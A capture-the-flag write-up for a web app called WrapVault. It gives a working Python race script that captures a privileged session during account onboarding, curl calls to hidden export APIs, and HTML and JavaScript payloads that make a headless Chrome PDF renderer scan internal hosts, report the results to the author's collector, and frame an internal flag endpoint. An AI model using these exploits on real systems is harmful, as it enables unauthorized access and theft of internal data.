# WrapVault

## Summary

a race, then a pdf. the async onboarding gives a new account a role for a split second, and a login that lands inside that window keeps it in its session, which opens the recap API the UI never calls. after that export prints my raw markdown in a headless chrome sitting next to the app, one iframe on `http://localhost:3000/internal/flag` and the flag is in the pdf

black box, express app with weak etags, you register, write a yearly recap in markdown, chat with "Riley" from support, and there's a KaTeX formula preview in a closed shadow root

## Recon

register itself answers something odd

```json
{"ok":true,"token":"EXnlWqq6vGvDcbsKtS60oWJrOFb7-pq4bprPW6pGVS8","role":null,"onboarding":"pending"}
```

role null, onboarding pending, and the statement already said new accounts finish onboarding asynchronously. i kept that in a corner and went read /js/bundle.js. three small functions at the top, nobody calls them, and each one fetches an url hidden in an `atob()`

![bundle.js](img/wrapvault/screen1.png)

once decoded, /api/v1/recaps/snapshot, /api/v1/recaps/report and /api/v1/recaps/export, and no button in the UI points at any of them. what do they say to me?

```bash
~ ❯ curl -s -H 'Content-Type: application/json' -d '{"recapId":1}' http://136.71.2.216:6015/api/v1/recaps/export
{"error":"Authentication required."}
~ ❯ curl -s -b wv_session=vtyG5u1fLw246EhtTMcqObJ46190nIuWVDN7wonbEcI -H 'Content-Type: application/json' -d '{"recapId":1}' http://136.71.2.216:6015/api/v1/recaps/export
{"error":"Forbidden."}
```

401 without a session, 403 with mine. same 403 for an id that doesn't exist, for `{}`, for a string, which means the role check runs before any lookup of the recap. and it never moved. 20 minutes after register, after a new login, right after register, always 403. `role` or `onboarding` in the register body are ignored, a `__proto__` too, and emails on wrapvault-looking domains change nothing

so what does onboarding do? since it's black box, my guess from timing was that the job touches the user while it runs, and that a session made by /api/auth/login copies the user at that moment. if the user goes through a better role for a short time, a login in between keeps the good one. the session from the register can't, it's created before the job even starts

first try, logins fired after the register answered, the server was slow and every login came back after 2.4 s, all 403. what worked is firing the logins while the register is still in flight, every 100 ms

```python
import sys
import threading
import time

import requests

base = "http://136.71.2.216:6015"
name = sys.argv[1]
email = f"cha.{name}@proton.me"
pw = "Wr4pv4ult!2026"
out = []


def login(delay):
    time.sleep(delay)
    s = requests.Session()
    s.post(f"{base}/api/auth/login", json={"email": email, "password": pw})
    t = round(time.time() - t0, 3)
    r = s.post(f"{base}/api/v1/recaps/snapshot", json={"recapId": 1})
    out.append((t, r.status_code, r.text, s.cookies.get("wv_session")))


t0 = time.time()
th = [threading.Thread(target=login, args=(d,)) for d in [0.1, 0.2, 0.3, 0.4, 0.5, 0.6, 0.7, 0.8]]
[x.start() for x in th]
r = requests.post(f"{base}/api/auth/register", json={"email": email, "username": f"cha_{name}", "password": pw})
print(round(time.time() - t0, 3), r.status_code, r.text)
[x.join() for x in th]
for x in sorted(out):
    print(*x)
```

```bash
~ ❯ python3 race.py rc4
0.334 200 {"ok":true,"token":"EXnlWqq6vGvDcbsKtS60oWJrOFb7-pq4bprPW6pGVS8","role":null,"onboarding":"pending"}
0.431 200 {"ok":true,"status":"queued","recapId":1} QXrFouBy9CzouLY-MrRHcgqZtTY1zSzChHhWRiKEVl4
0.551 200 {"ok":true,"status":"queued","recapId":1} LuNf1pDFjIiNawhUiYA1Xzo5G8KOR5cYz4fkCcEL-K4
0.64 403 {"error":"Forbidden."} GMrn3EPVqRw40F26htCTe2SXfNZ8GfkfHoIR4sE5W1A
0.751 403 {"error":"Forbidden."} WjhChRbexPwnpo4KwFok1SdbHoZ12_7vGy0J42-q_HE
0.847 403 {"error":"Forbidden."} 0-iFvzcTIsqIys9dl5Y7_v9TwfJ8eZjQxgQ4WDATNfY
0.932 403 {"error":"Forbidden."} KG8x2EXloajgFOSShPzKkS9acI0qAckdS10oiQkQmZg
1.112 403 {"error":"Forbidden."} NVfBj80qE1D07QHt4WFxBJAwVR84ShOeNWqIUq78yLg
1.114 403 {"error":"Forbidden."} 8Zsmz8Acq2l_9PvTGIe-oZsMo9E0GSh2Q2zfzEr2z7Y
```

two sessions made about 0.1 and 0.2 s after the register came back get `queued`, everything after is 403 again. tiny window, but the cookie has `Max-Age=7200`, two hours with the good role, plenty

## Exploitation

export first, it gives the file straight back while snapshot only says queued. on the site the recap is rendered through a sanitizer (`<b>` and `<i>` survive, a `javascript:` href loses its href, iframes disappear), but the hint under the textarea says notes are "saved, and exported, exactly as you type them". raw in the export then?

i published a recap with a markdown image, an `<img>` and an `<iframe>`, all three pointing at my collector, and exported it. all three hit, from a `HeadlessChrome` user agent, and the pdf title says where it was printed

```bash
~ ❯ pdfinfo export.pdf | grep Title
Title:           localhost:35601/#
```

chrome prints a page served on localhost, random port each export. js runs too, careful though, a bare `<script src>` didn't load every time in this renderer, an `<img src=x onerror>` that appends the script did. my first js sent back `location`, `http://localhost:44173/`, and the root of that origin is a directory listing, "Files within wrapvault-render-xEA9g8/". a throwaway static server on a temp folder, my page and nothing else

where's the flag endpoint then? the renderer sits inside the deployment, so i asked it which hosts answer. no-cors fetch, an opaque answer means something listens, a TypeError means nothing

```js
const hosts=["localhost","127.0.0.1","web"];
const ports=[3000];
const out=[];
await Promise.all(hosts.flatMap(h=>ports.map(async p=>{const u="http://"+h+":"+p+"/";const c=new AbortController();setTimeout(()=>c.abort(),2500);try{await fetch(u,{mode:"no-cors",signal:c.signal});out.push(h+":"+p);}catch(e){}})));
S("alive",out.join(' '));
```

and my collector got

```text
2026-12-19 13:39:36.722 | b'localhost:3000 127.0.0.1:3000 web:3000'
```

port 3000, the app itself (web is its compose name i guess). from outside, /internal/flag on the app is the normal 404 page, from inside it could answer something else. no need to read a cross origin answer from js either, chrome prints an iframe with whatever it loaded, the pdf is my read channel. one iframe on /internal/flag with a label above

![payload](img/wrapvault/screen2.png)

on the site the same recap shows only the labels, the sanitizer ate the iframes

![recap page](img/wrapvault/screen3.png)

and the export has the flag in the frame under `/internal/flag`

![export pdf](img/wrapvault/screen4.png)

## Steps to reproduce

1. race for a session with the script above, keep a cookie from a `queued` line (register is limited to 10 per minute, a new name each try)

2. payload.md

```html
# Loops 6

<p>P=/internal/flag</p><iframe src="http://localhost:3000/internal/flag" width="700" height="60"></iframe>
```

3. published with the raced cookie, the redirect gives the id

```bash
~ ❯ curl -s -i -b "wv_session=QXrFouBy9CzouLY-MrRHcgqZtTY1zSzChHhWRiKEVl4" --data-urlencode 'title=Late night loops 6' --data-urlencode description@payload.md http://136.71.2.216:6015/recaps | grep -i '^location'
Location: /recaps/2537
```

4. export, then read the pdf

```bash
~ ❯ curl -s -b "wv_session=QXrFouBy9CzouLY-MrRHcgqZtTY1zSzChHhWRiKEVl4" -H 'Content-Type: application/json' -d '{"recapId":2537}' http://136.71.2.216:6015/api/v1/recaps/export -o export.pdf
~ ❯ pdftotext -layout export.pdf - | grep -v '^\s*$' | head -3
Loops 6
P=/internal/flag
 flag{...}
```
